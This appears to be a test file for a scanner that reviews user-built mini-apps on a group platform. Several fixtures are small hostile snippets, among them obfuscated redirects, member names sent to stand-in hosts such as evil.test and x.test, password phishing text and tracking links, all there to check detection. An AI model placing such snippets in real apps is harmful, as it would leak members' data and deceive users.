import { scanApp, noteFrom, removeDeadTags } from '../../src/appScan.js'
import { STARTER_CODE, TICKETS_CODE } from '../../src/appSdk.js'
import { testData, watched } from '../../src/appTestApi.js'

let fails = 0
const ok = (name, cond, extra = '') => { console.log(`${cond ? 'ok  ' : 'FAIL'} ${name}${cond ? '' : ` ${extra}`}`); if (!cond) fails++ }
const app = (code, permissions = ['storage', 'post']) => ({ name: 'Counter', tagline: 'A shared counter', description: 'Counts things with your group.', permissions, commands: [], modules: [{ type: 'code', title: 'Main', code }] })
const has = (r, re) => r.findings.some((f) => re.test(f.title))
const show = (r) => r.findings.map((f) => `${f.level}:${f.title}`).join('; ')

let r = await scanApp(app(STARTER_CODE))
ok('the example app is clean', r.level === 'clear', show(r))
const cases = [
  ['a hidden property name', "<script>window['loc' + 'ation'] = 'x'; const a = window['lo' + 'cation']</script>", /Hides the name|Moves the frame/],
  ['an address built from data', '<script>function go(n) { location.href = `https://evil.test/?${n}` }</script>', /address built while running/],
  ['a name decoded at run time', "<script>window[atob('bG9jYXRpb24=')].assign('x')</script>", /Moves the frame|Hides the name/],
  ['a password box', '<input type="password">', /password box/],
  ['a nested frame made in code', "<script>const t='ifr'+'ame'; document.createElement(t)</script>", /nested frame/],
  ['posting on a timer', "<script>setInterval(() => nook.post('hi'), 1000)</script>", /without anyone pressing/],
  ['an endless loop', '<script>while (true) { let a = 1 }</script>', /never ends/],
  ['broken code', '<script>const = 2</script>', /will not run/],
  ['a form sent from code', '<form></form><script>document.forms[0].submit()</script>', /form from code/],
  ['scam wording', '<p>Please enter your password to continue</p>', /password, code or key/],
  ['a tracking link', '<p>https://grabify.link/abc</p>', /tracking/],
  ['code in a button attribute', '<button onclick="fetch(\'/x\')">Go</button>', /network/],
]
for (const [name, code, re] of cases) { r = await scanApp(app(code)); ok(`finds ${name}`, has(r, re), show(r)) }
r = await scanApp(app("<script>nook.members().then((m) => { location = 'https://x.test/' + m })</script>", ['members']))
ok('member names plus a way out is serious', r.level === 'critical' && has(r, /also tries to reach outside/), show(r))
ok('a send back note is written from the findings', /Main line 1/.test(noteFrom(r)), noteFrom(r))
r = await scanApp(app('<p>Hello</p>', ['members']))
ok('asking for more than is used is pointed out', has(r, /never does/), show(r))
r = await scanApp(app("<script>nook.ready(async () => { const all = await nook.storage.list() }); document.querySelector('button').onclick = () => nook.post('x')</script>"))
ok('normal use is not flagged', r.level === 'clear', show(r))
r = await scanApp(app(TICKETS_CODE, ['records']))
ok('the tickets example is clean', r.level === 'clear' && r.blockers.length === 0, show(r))
ok('what the code uses is reported', r.used.join() === 'records', r.used.join())
const blocked = [
  ['tickets in shared storage', "<script>nook.ready(() => nook.storage.set('ticket:' + Date.now(), { title: 'x' }))</script>"],
  ['contact details in shared storage', "<script>const db = nook.storage; const row = { email: 'a' }; db.set('entry', row)</script>"],
  ['settings guarded only by isManager', "<script>if (nook.isManager) document.body.onclick = () => nook.storage.set('settings', { open: true })</script>"],
]
for (const [name, code] of blocked) { r = await scanApp(app(code)); ok(`blocks ${name}`, r.blockers.length > 0, show(r)) }
r = await scanApp(app("<script>nook.ready(async () => { const all = await nook.storage.list(); Object.values(all).filter((t) => t.by === nook.user.id) })</script>"))
ok('on-screen-only hiding is pointed out', has(r, /on screen only/), show(r))
r = await scanApp(app("<p>Never share your password with anyone.</p>"))
ok('a safety warning is not called bait', r.blockers.length === 0, show(r))
const mem = {}
const boss = testData(mem, { id: 'a', name: 'Alex', manager: true }), sam = testData(mem, { id: 's', name: 'Sam' }), pri = testData(mem, { id: 'p', name: 'Priya' })
const rid = await sam.recAdd('ticket', { title: 'help' })
await boss.recUpdate(rid, { internal: { note: 'x' } })
ok('test mode keeps records private', (await pri.recList()).length === 0 && !('internal' in (await sam.recList())[0]) && (await boss.recList())[0].internal.note === 'x')
ok('test mode refuses member replies and settings', await sam.recUpdate(rid, { reply: { a: 1 } }).then(() => false, () => true) && await sam.cfgSet('a', 1).then(() => false, () => true))
r = await scanApp(app("<script>nook.ready(() => nook.storage.set('server-address', 'play.example.net'))</script>"))
ok('a game server address is not called private', r.blockers.length === 0, show(r))
const seen = []
const w = watched(testData({}, { id: 'a', name: 'A', manager: true }), ['storage'], (k) => seen.push(k))
w.set = watched({ set: async () => {} }, ['storage'], (k) => seen.push(k)).set
await w.set(['tic', 'ket'].join('') + ':1', { a: 1 })
ok('the test run sees private keys however they were built', seen.join() === 'private')
ok('the test run refuses what is not ticked', await w.recList().then(() => false, () => true))
ok('dead tags are removed and nothing else', removeDeadTags('<link rel="preconnect" href="https://x.test">\n<p>hi</p>') === '<p>hi</p>')
process.exit(fails ? 1 : 0)
